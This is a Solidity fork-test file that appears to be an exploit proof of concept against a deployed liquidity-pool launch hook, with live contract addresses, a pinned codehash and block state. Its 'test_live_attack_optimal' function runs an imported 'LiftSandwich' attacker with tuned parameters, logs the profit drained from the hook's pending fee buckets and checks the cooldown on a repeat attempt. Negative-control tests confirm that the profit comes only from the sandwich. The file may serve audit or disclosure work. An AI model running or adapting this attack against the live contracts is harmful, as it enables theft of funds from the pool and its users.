// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/MockUSDC.sol";
import "../src/LiftSandwich.sol";

interface HEVM64 {
    function etch(address where, bytes calldata code) external;
}
interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IHookViewX {
    function pendingOf(bytes32) external view returns (uint128, uint128);
    function distributorOf(bytes32) external view returns (address);
}
interface IStateViewX {
    function getSlot0(bytes32) external view returns (uint160, int24, uint24, uint24);
    function getLiquidity(bytes32) external view returns (uint128);
}
library console64 {
    address constant CONSOLE_ADDRESS = address(0x000000000000000000636F6e736F6c652e6c6f67);
    function log(string memory p0, uint256 p1) internal view { (bool i,) = CONSOLE_ADDRESS.staticcall(abi.encodeWithSignature("log(string,uint256)", p0, p1)); i; }
    function log(string memory p0, int256 p1) internal view { (bool i,) = CONSOLE_ADDRESS.staticcall(abi.encodeWithSignature("log(string,int256)", p0, p1)); i; }
    function log(string memory p0, address p1) internal view { (bool i,) = CONSOLE_ADDRESS.staticcall(abi.encodeWithSignature("log(string,address)", p0, p1)); i; }
    function log(string memory p0, bool p1) internal view { (bool i,) = CONSOLE_ADDRESS.staticcall(abi.encodeWithSignature("log(string,bool)", p0, p1)); i; }
}

contract RoundTripOnly {
    IPoolManagerMin constant PM = IPoolManagerMin(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address constant USDC = 0x3600000000000000000000000000000000000000;
    address constant HOOK = 0xca55CDde6578F6f8113dd339520E13418Abc2acC;
    uint160 constant MIN_SQRT = 4295128740;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970341;

    function run(address token, uint256 frontQuoteIn) external returns (int256 profit) {
        uint256 u0 = IERC20X(USDC).balanceOf(address(this));
        PM.unlock(abi.encode(token, true, -int256(frontQuoteIn)));
        uint256 tb = IERC20X(token).balanceOf(address(this));
        PM.unlock(abi.encode(token, false, -int256(tb)));
        profit = int256(IERC20X(USDC).balanceOf(address(this))) - int256(u0);
    }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "not pm");
        (address token, bool zeroForOne, int256 amountSpecified) = abi.decode(data, (address, bool, int256));
        IPoolManagerMin.PoolKey memory key = IPoolManagerMin.PoolKey(USDC, token, 0, 200, HOOK);
        IPoolManagerMin.SwapParams memory p = IPoolManagerMin.SwapParams(zeroForOne, amountSpecified, zeroForOne ? MIN_SQRT : MAX_SQRT);
        int256 d = PM.swap(key, p, "");
        int128 a0 = int128(d >> 128);
        int128 a1 = int128(d);
        _settleOrTake(USDC, a0);
        _settleOrTake(token, a1);
        return abi.encode(d);
    }
    function _settleOrTake(address c, int128 a) internal {
        if (a < 0) {
            uint256 amt = uint256(int256(-a));
            PM.sync(c);
            require(IERC20X(c).transfer(address(PM), amt), "transfer");
            PM.settle();
        } else if (a > 0) {
            PM.take(c, address(this), uint256(int256(a)));
        }
    }
}

contract EX64ForkTest {
    HEVM64 constant vm = HEVM64(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDC = 0x3600000000000000000000000000000000000000;
    address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant HOOK = 0xca55CDde6578F6f8113dd339520E13418Abc2acC;
    address constant BIRDIE = 0x5EEAc08de1E49a049281DA67Eae4b90AeB9D0087;
    bytes32 constant BIRDIE_POOL = 0xe27e6335685d6751b6b1819b66b35032e9ae58599136c4bbaa5a226ab16e662b;
    address constant STATEVIEW = 0xF3334192D15450CdD385c8B70e03f9A6bD9E673b;

    // live pinned values at Arc block 37616682 (2026-12-22T01:04:56Z)
    uint256 constant LIVE_HOOK_USDC = 385075048;
    uint256 constant LIVE_PM_USDC = 2456679941385;
    uint256 constant LIVE_PEND_LOW = 56958626;
    uint256 constant LIVE_PEND_HIGH = 56958626;

    function setUp() public {
        MockUSDC mock = new MockUSDC();
        vm.etch(USDC, address(mock).code);
        MockUSDC(USDC).setBalance(HOOK, LIVE_HOOK_USDC);
        MockUSDC(USDC).setBalance(PM, LIVE_PM_USDC);
    }

    function test_fork_state_pinned() public {
        require(HOOK.code.length == 22832, "hook size");
        require(HOOK.codehash == 0x4ab6ea2220eabb882838be7c877e0e9cf53791295c43f68e5c24c8e96fac7ac7, "hook codehash");
        require(IHookViewX(HOOK).distributorOf(BIRDIE_POOL) == 0x86551549D9B88675551d56DFF171AfEDab36ce75, "distributor");
        (uint128 pl, uint128 ph) = IHookViewX(HOOK).pendingOf(BIRDIE_POOL);
        require(pl == LIVE_PEND_LOW && ph == LIVE_PEND_HIGH, "pending mismatch");
        require(IERC20X(USDC).balanceOf(HOOK) == LIVE_HOOK_USDC, "hook bal");
        require(IERC20X(USDC).balanceOf(PM) == LIVE_PM_USDC, "pm bal");
        (uint160 sqrtP, int24 tick, uint24 lpFee, uint24 protocolFee) = IStateViewX(STATEVIEW).getSlot0(BIRDIE_POOL);
        uint128 liq = IStateViewX(STATEVIEW).getLiquidity(BIRDIE_POOL);
        console64.log("pinned_tick", int256(tick));
        console64.log("pinned_sqrtPriceX96", uint256(sqrtP));
        console64.log("pinned_lpFee", uint256(lpFee));
        console64.log("pinned_protocolFee", uint256(protocolFee));
        console64.log("pinned_liquidity", uint256(liq));
        console64.log("pinned_pending_low", uint256(pl));
        console64.log("pinned_pending_high", uint256(ph));
    }

    function test_live_attack_optimal() public {
        require(HOOK.code.length == 22832 && HOOK.codehash == 0x4ab6ea2220eabb882838be7c877e0e9cf53791295c43f68e5c24c8e96fac7ac7, "hook");
        LiftSandwich attacker = new LiftSandwich();
        MockUSDC(USDC).setBalance(address(attacker), 1_000_000e6);
        (uint128 pl0, uint128 ph0) = IHookViewX(HOOK).pendingOf(BIRDIE_POOL);
        uint256 hookBefore = IERC20X(USDC).balanceOf(HOOK);
        (int256 profit, uint256 gasUsed) = attacker.attack(BIRDIE, 100e6, 3.72e16, 2.8239e25, 1e12);
        (uint128 pl1, uint128 ph1) = IHookViewX(HOOK).pendingOf(BIRDIE_POOL);
        console64.log("live_optimal_profit_raw", profit);
        console64.log("live_optimal_gas", gasUsed);
        console64.log("attacker_usdc_after", IERC20X(USDC).balanceOf(address(attacker)));
        console64.log("attacker_birdie_after", IERC20X(BIRDIE).balanceOf(address(attacker)));
        console64.log("hook_usdc_before", hookBefore);
        console64.log("hook_usdc_after", IERC20X(USDC).balanceOf(HOOK));
        console64.log("pending_low_before", uint256(pl0));
        console64.log("pending_low_after", uint256(pl1));
        console64.log("pending_high_before", uint256(ph0));
        console64.log("pending_high_after", uint256(ph1));
        require(profit > 0, "not profitable");
        require(IERC20X(BIRDIE).balanceOf(address(attacker)) == 0, "leftover token");
        require(pl1 < pl0 && ph1 < ph0, "pending not spent");

        // Immediate repeat attempt: 240-block per-pool cooldown (or spent buckets) must revert.
        (bool ok2, bytes memory ret2) = HOOK.call(
            abi.encodeWithSignature(
                "compound((address,address,uint24,int24,address),uint256,uint256,uint256)",
                ILaunchHookMin.PoolKey(USDC, BIRDIE, 0, 200, HOOK),
                uint256(3.72e16),
                uint256(2.8239e25),
                uint256(1e12)
            )
        );
        console64.log("immediate_repeat_success", ok2);
        bytes4 sel2;
        if (ret2.length >= 4) assembly { sel2 := mload(add(ret2, 32)) }
        console64.log("immediate_repeat_revert_or_zero_selector", uint256(uint32(sel2)));
        require(!ok2, "repeat unexpectedly succeeded");
    }

    function test_negative_roundtrip_no_compound() public {
        RoundTripOnly rt = new RoundTripOnly();
        MockUSDC(USDC).setBalance(address(rt), 1_000_000e6);
        (bool ok, bytes memory ret) = address(rt).call(abi.encodeWithSignature("run(address,uint256)", BIRDIE, uint256(100e6)));
        require(ok, "roundtrip call failed");
        int256 p = abi.decode(ret, (int256));
        console64.log("negative_roundtrip_profit_raw", p);
        console64.log("negative_roundtrip_usdc_after", IERC20X(USDC).balanceOf(address(rt)));
        require(p < 0, "roundtrip should lose fees");
    }

    function test_negative_compound_only() public {
        uint256 beforeBal = IERC20X(USDC).balanceOf(address(this));
        (uint128 pl0, uint128 ph0) = IHookViewX(HOOK).pendingOf(BIRDIE_POOL);
        ILaunchHookMin(HOOK).compound(
            ILaunchHookMin.PoolKey(USDC, BIRDIE, 0, 200, HOOK),
            3.72e16,
            2.8239e25,
            1e12
        );
        (uint128 pl1, uint128 ph1) = IHookViewX(HOOK).pendingOf(BIRDIE_POOL);
        uint256 afterBal = IERC20X(USDC).balanceOf(address(this));
        console64.log("negative_compound_only_caller_usdc_before", beforeBal);
        console64.log("negative_compound_only_caller_usdc_after", afterBal);
        console64.log("negative_compound_only_pending_low_after", uint256(pl1));
        console64.log("negative_compound_only_pending_high_after", uint256(ph1));
        require(afterBal == beforeBal, "caller unexpectedly gained USDC");
        require(pl1 < pl0 && ph1 < ph0, "compound did not spend pending");
    }
}
